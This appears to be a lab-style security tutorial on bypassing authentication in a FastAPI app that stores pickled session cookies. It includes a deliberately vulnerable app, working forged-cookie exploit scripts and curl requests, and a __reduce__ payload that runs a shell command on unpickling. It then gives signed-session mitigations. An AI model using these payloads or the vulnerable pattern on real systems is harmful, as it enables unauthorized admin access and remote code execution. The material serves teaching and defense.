---
title: Authentication Bypass via Unsafe Python Deserialization
tags:
- Cybersecurity
- Security
- Python
- Deserialization
- Pickle
- FastAPI
- Pentesting
author: Mohammad Askar
source_url: https://pyfu.io/python-based-web-application-attacks/authentication-and-authorization-attacks/authentication-bypass-via-unsafe-python-deserialization/
---

# Authentication Bypass via Unsafe Python Deserialization

> Notes in my own words, following the structure of the original PyFu page. Read the source for the author's full write-up.

Some apps skip JWTs and signed cookies entirely and store session state by pickling a Python object straight into a cookie. That collapses two risks into one: the session becomes tamperable (privilege escalation), and unpickling attacker-controlled bytes can mean remote code execution. Both come from the same root cause — the app trusts attacker-controlled bytes during deserialization.

`pickle` serializes complex Python objects to byte streams and back. When session/auth data is pickled, an attacker who can craft a pickled object can escalate privileges or execute code. Unlike a JWT or a signed cookie, pickled data carries **no built-in integrity check** — if the app unpickles user-controlled data without validation, any attribute (role, user ID, anything) can be changed freely.

### Vulnerable Application Example

A FastAPI app that keeps session state as a pickled, base64-encoded cookie:

```python
from fastapi import FastAPI, Response, Cookie, HTTPException
from fastapi.responses import JSONResponse
import pickle
import base64
from typing import Optional

app = FastAPI(title="Session Management API")

class UserSession:
    def __init__(self, user_id: str, username: str, role: str):
        self.user_id = user_id
        self.username = username
        self.role = role

def create_session_cookie(session: UserSession) -> str:
    """Serialize session object to base64-encoded pickle."""
    pickled = pickle.dumps(session)
    return base64.b64encode(pickled).decode('utf-8')

def load_session_cookie(cookie_value: str) -> UserSession:
    """Deserialize session from base64-encoded pickle."""
    try:
        pickled = base64.b64decode(cookie_value)
        # Vulnerable: unpickling user-controlled data
        session = pickle.loads(pickled)
        return session
    except Exception:
        raise HTTPException(status_code=401, detail="Invalid session")

@app.post("/api/login")
def login(username: str, password: str, response: Response):
    """Authenticate user and set session cookie."""
    if username == "guest" and password == "guest123":
        session = UserSession(
            user_id="user_001",
            username="guest",
            role="user"
        )
        cookie_value = create_session_cookie(session)
        response.set_cookie(key="session", value=cookie_value)
        return {"message": "Login successful", "role": session.role}

    raise HTTPException(status_code=401, detail="Invalid credentials")

@app.get("/api/profile")
def get_profile(session: Optional[str] = Cookie(None)):
    """Get current user profile from session cookie."""
    if not session:
        raise HTTPException(status_code=401, detail="No session cookie")

    user_session = load_session_cookie(session)

    return {
        "user_id": user_session.user_id,
        "username": user_session.username,
        "role": user_session.role
    }

@app.get("/api/admin/panel")
def admin_panel(session: Optional[str] = Cookie(None)):
    """Admin-only endpoint."""
    if not session:
        raise HTTPException(status_code=401, detail="No session cookie")

    user_session = load_session_cookie(session)

    if user_session.role != "admin":
        raise HTTPException(status_code=403, detail="Admin access required")

    return {
        "message": "Welcome to admin panel",
        "admin_user": user_session.username,
        "secret_data": "Sensitive admin information here"
    }

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=8000)
```

### The Vulnerability

Serialization side:

```python
def create_session_cookie(session: UserSession) -> str:
    pickled = pickle.dumps(session)
    return base64.b64encode(pickled).decode('utf-8')
```

Deserialization side, with no integrity check:

```python
def load_session_cookie(cookie_value: str) -> UserSession:
    pickled = base64.b64decode(cookie_value)
    session = pickle.loads(pickled)  # Vulnerable!
    return session
```

The cookie is just base64-encoded pickle data — no signature, no encryption. An attacker can:

1. Decode the cookie to see its structure.
2. Build a new pickled object with modified attributes.
3. Encode it and send it back to the server.

### Exploitation: Privilege Escalation

Login as a regular user first and capture the session cookie:

```bash
curl -X POST "http://pyfu.local/fastapi-fu/fastapi-pickle-auth-bypass/api/login?username=guest&password=guest123" -c cookies.txt
```

The cookie is a base64-encoded pickle of a `UserSession` with `role="user"`.

To escalate, craft a new pickled session with `role="admin"`:

```python
import pickle
import base64

class UserSession:
    def __init__(self, user_id: str, username: str, role: str):
        self.user_id = user_id
        self.username = username
        self.role = role

# Create admin session
admin_session = UserSession(
    user_id="user_001",
    username="guest",
    role="admin"  # Changed from "user" to "admin"
)

# Serialize and encode
pickled = pickle.dumps(admin_session)
malicious_cookie = base64.b64encode(pickled).decode('utf-8')

print(f"Malicious cookie: {malicious_cookie}")
```

Resulting cookie (example):

```text
gASVRgAAAAAAAACMCF9fbWFpbl9flIwLVXNlclNlc3Npb26Uk5QpgZR9lCiMB3VzZXJfaWSUjAh1c2VyXzAwMZSMCHVzZXJuYW1llIwFZ3Vlc3SUjARyb2xllIwFYWRtaW6UdWIu
```

Use it to hit the admin panel:

```bash
curl -X GET http://pyfu.local/fastapi-fu/fastapi-pickle-auth-bypass/api/admin/panel \
  -H "Cookie: session=gASVRgAAAAAAAACMCF9fbWFpbl9flIwLVXNlclNlc3Npb26Uk5QpgZR9lCiMB3VzZXJfaWSUjAh1c2VyXzAwMZSMCHVzZXJuYW1llIwFZ3Vlc3SUjARyb2xllIwFYWRtaW6UdWIu"
```

The server unpickles the cookie, sees `role="admin"`, and grants access.

### Understanding the Pickle Format

To modify an existing cookie rather than build one from scratch, decode and inspect it:

```python
import pickle
import base64

# Original cookie from server
original_cookie = "gASVRQAAAAAAAACMCF9fbWFpbl9flIwLVXNlclNlc3Npb26Uk5QpgZR9lCiMB3VzZXJfaWSUjAh1c2VyXzAwMZSMCHVzZXJuYW1llIwFZ3Vlc3SUjARyb2xllIwEdXNlcpR1Yi4="

# Decode and unpickle
pickled_data = base64.b64decode(original_cookie)
session = pickle.loads(pickled_data)

print(f"User ID: {session.user_id}")
print(f"Username: {session.username}")
print(f"Role: {session.role}")

# Modify the role
session.role = "admin"

# Re-pickle and encode
modified_pickle = pickle.dumps(session)
malicious_cookie = base64.b64encode(modified_pickle).decode('utf-8')

print(f"\nModified cookie: {malicious_cookie}")
```

### Beyond Privilege Escalation: Code Execution

Pickle deserialization can go further than data tampering — straight to RCE. The `__reduce__` method lets an object define how it reconstructs itself, which an attacker can abuse directly:

```python
import pickle
import base64
import os

class MaliciousSession:
    def __reduce__(self):
        # This will execute when unpickled
        return (os.system, ("id > /tmp/pwned",))

payload = pickle.dumps(MaliciousSession())
malicious_cookie = base64.b64encode(payload).decode('utf-8')

print(f"RCE payload: {malicious_cookie}")
```

When the server calls `pickle.loads()` on this cookie, the embedded command executes.

### Why This Matters, Offensively

A pickled session pays out twice from one primitive: the same byte stream that flips `role="user"` to `role="admin"` can also carry a `__reduce__` gadget for code execution — so one finding spans privilege escalation **and** full RCE on the host. There's usually no signing key to recover and no signature to forge; just rebuild the object you want and present it, which makes this a higher-value target than a leaked secret key (no crypto in the way at all).

Spotting it in Python apps:

- **Base64 blobs that decode to `\x80\x05`** (shown as `gAS`/`gA` prefixes before decoding) — the pickle protocol header, the single most reliable tell that a session is a raw pickle rather than a JWT or an `itsdangerous` token.
- **Session cookies with no dot-delimited segments and no visible signature.** A JWT has two dots; a signed Flask cookie has a trailing HMAC; a bare pickle has neither — a structureless opaque blob is worth decoding immediately.
- **`pickle.loads`, `cloudpickle.loads`, or `pickle.load` reachable from any request-derived value** — grep the codebase for these on cookies, headers, form fields, cache entries, or message-queue payloads.
- **Custom session classes serialized "for convenience"** instead of a framework session backend — the pattern that leads developers to reach for pickle in the first place.

**Defender takeaway:** treat any pickle-backed session as already compromised and migrate to a signed, opaque server-side session — the bypass needs no key and no login.

### Proof of Exploitation (PyFu Lab)

Bring the lab up:

```bash
$ docker compose up -d --build fastapi-pickle-auth-bypass
```

Lab app: `PyFuLabs/fastapi-fu/fastapi-pickle-auth-bypass`. The session cookie is a base64-encoded pickle of a `UserSession`, so a client can build one with `role="admin"` and present it directly:

```bash
# forge a pickled UserSession(role="admin") and base64-encode it
python3 -c 'import pickle,base64;from app import UserSession;print(base64.b64encode(pickle.dumps(UserSession("evil","attacker","admin"))).decode())'

curl -s "http://pyfu.local/fastapi-fu/fastapi-pickle-auth-bypass/api/admin/panel" \
  -b "session=<forged-cookie>"
```

```json
{"message":"Welcome to admin panel","admin_user":"attacker","secret_data":"Sensitive admin information here"}
```

`pickle.loads` rebuilds the attacker-controlled object verbatim, so a forged cookie becomes an admin session with no login at all.

### Mitigation

Never use `pickle` for user-controlled data. Use signed and encrypted session storage instead:

```python
from itsdangerous import URLSafeTimedSerializer
import json

SECRET_KEY = "your-secret-key-here"
serializer = URLSafeTimedSerializer(SECRET_KEY)

def create_session_cookie(session_data: dict) -> str:
    """Create signed session cookie."""
    return serializer.dumps(session_data)

def load_session_cookie(cookie_value: str, max_age: int = 3600) -> dict:
    """Load and verify signed session cookie."""
    try:
        return serializer.loads(cookie_value, max_age=max_age)
    except Exception:
        raise HTTPException(status_code=401, detail="Invalid or expired session")
```

Or use JWTs, or server-side session storage where only an opaque session ID is handed to the client.
